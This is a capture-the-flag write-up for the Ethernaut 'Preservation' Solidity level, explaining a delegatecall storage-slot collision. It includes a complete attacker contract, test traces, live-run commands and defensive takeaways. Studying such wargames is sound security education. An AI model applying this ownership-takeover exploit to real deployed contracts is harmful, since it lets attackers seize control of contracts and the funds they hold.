# 16 - Preservation

## 1. Challenge Overview

- **Objective**: Claim ownership of `Preservation` (`owner == player`).
- **Vulnerability Category**: `delegatecall` Storage Slot Collision / Stateful Contract Used as Library (SWC-112).

---

## 2. Annotated Source Code

```solidity
// SPDX-License-Identifier: MIT
pragma solidity ^0.8.0;

contract Preservation {
    address public timeZone1Library; // SLOT 0
    address public timeZone2Library; // SLOT 1
    address public owner;            // SLOT 2
    uint256 storedTime;              // SLOT 3

    // constant -> baked into bytecode, takes 0 storage slots
    bytes4 constant setTimeSignature = bytes4(keccak256("setTime(uint256)"));

    constructor(address _timeZone1LibraryAddress, address _timeZone2LibraryAddress) {
        timeZone1Library = _timeZone1LibraryAddress;
        timeZone2Library = _timeZone2LibraryAddress;
        owner = msg.sender;
    }

    function setFirstTime(uint256 _timeStamp) public {
        timeZone1Library.delegatecall(abi.encodePacked(setTimeSignature, _timeStamp));
    }

    function setSecondTime(uint256 _timeStamp) public {
        timeZone2Library.delegatecall(abi.encodePacked(setTimeSignature, _timeStamp));
    }
}

contract LibraryContract {
    uint256 storedTime; // SLOT 0 (collides with Preservation.timeZone1Library!)

    function setTime(uint256 _time) public {
        storedTime = _time;
    }
}
```

---

## 3. Study Notes & Observations

### A. Storage Slot Alignment Across `delegatecall`

`delegatecall` executes the target contract's bytecode inside the **caller's storage context**, resolving state variables purely by **slot index**, not variable name:

| Slot  | `Preservation`                    | `LibraryContract`                   | `PreservationAttack`               |
| :---: | :-------------------------------- | :---------------------------------- | :--------------------------------- |
| **0** | `address public timeZone1Library` | `uint256 storedTime` _(Collision!)_ | `address public timeZone1Library`  |
| **1** | `address public timeZone2Library` | _(empty)_                           | `address public timeZone2Library`  |
| **2** | `address public owner`            | _(empty)_                           | `address public owner` _(Target!)_ |
| **3** | `uint256 storedTime`              | _(empty)_                           | _(not needed)_                     |

### B. Two-Step Takeover

1. **Step 1 — Overwrite Slot 0 (`timeZone1Library`)**:
   - Call `preservation.setFirstTime(uint256(uint160(address(attackerContract))))`.
   - `Preservation` delegates to `LibraryContract.setTime(_time)`, which runs `sstore(0, _time)`.
   - Because Slot 0 in `Preservation` is `timeZone1Library`, `timeZone1Library` is overwritten with `address(PreservationAttack)`.
2. **Step 2 — Overwrite Slot 2 (`owner`)**:
   - Call `preservation.setFirstTime(uint256(uint160(player)))`.
   - `Preservation` now delegates to `PreservationAttack.setTime(_time)`.
   - Because `PreservationAttack` declares three `address` state variables matching Slots 0, 1, and 2, `owner = address(uint160(_time))` runs `sstore(2, _time)`—overwriting `Preservation.owner` with `player`.

### C. Type Casting Note (`address` $\leftrightarrow$ `uint256`)

- `setFirstTime` accepts `uint256`, so an `address` (160 bits) must be converted via `uint256(uint160(addr))` (same-width cross-type cast `address -> uint160`, then integer widening `uint160 -> uint256`).
- Inside `PreservationAttack.setTime(uint256 _time)`, converting back to `address` follows the reverse chain: `address(uint160(_time))`.

---

## 4. Exploit Execution & Verification

### Attacker Contract (`src/attackers/PreservationAttack.sol`)

```solidity
contract PreservationAttack {
    address public timeZone1Library; // SLOT 0
    address public timeZone2Library; // SLOT 1
    address public owner;            // SLOT 2

    function setTime(uint256 _time) public {
        owner = address(uint160(_time));
    }
}
```

### Local Foundry Test (`test/16-Preservation.t.sol`)

```bash
forge test --match-contract PreservationTest -vvvv
```

```text
Ran 2 tests for test/16-Preservation.t.sol:PreservationTest
[PASS] test_InitialPreservationState() (gas: 20056)
[PASS] test_TwoStepDelegatecallOwnershipTakeover() (gas: 38255)
Logs:
  Local PoC Success: timeZone1Library hijacked to: 0xce110ab5927CC46905460D930CCa0c6fB4666219
  Local PoC Success: owner is now: 0x44E97aF4418b7a17AABD8090bEA0A471a366305C
Suite result: ok. 2 passed; 0 failed; 0 skipped; finished in 5.63ms (4.46ms CPU time)
```

Trace confirms both `delegatecall` hops:

```text
    ├─ [8389] Preservation::setFirstTime(1176432144366768808745689628901707106604976333337)
    │   ├─ [3087] LibraryContract::setTime(...) [delegatecall]
    ├─ [8578] Preservation::setFirstTime(393418156862183951617324381120430891984830738524)
    │   ├─ [5276] PreservationAttack::setTime(...) [delegatecall]
```

### Live Execution (`script/16-Preservation.s.sol`)

```bash
make sim LEVEL=16
make exploit LEVEL=16
```

---

## 5. Key Security Takeaways

1. **Use `library` instead of `contract` for stateless library code**: Solidity's `library` keyword forbids declaring state variables, preventing storage slot collisions at compile time.
2. **Never ignore low-level `delegatecall` return values**: Check `(bool ok, ) = target.delegatecall(...)` and revert on failure.
3. **Storage layouts must match across any `delegatecall` boundary**: When using upgradeable proxies, isolate proxy pointers in dedicated ERC-1967 / ERC-7201 storage slots so implementation writes can never overwrite proxy addresses or admin slots.
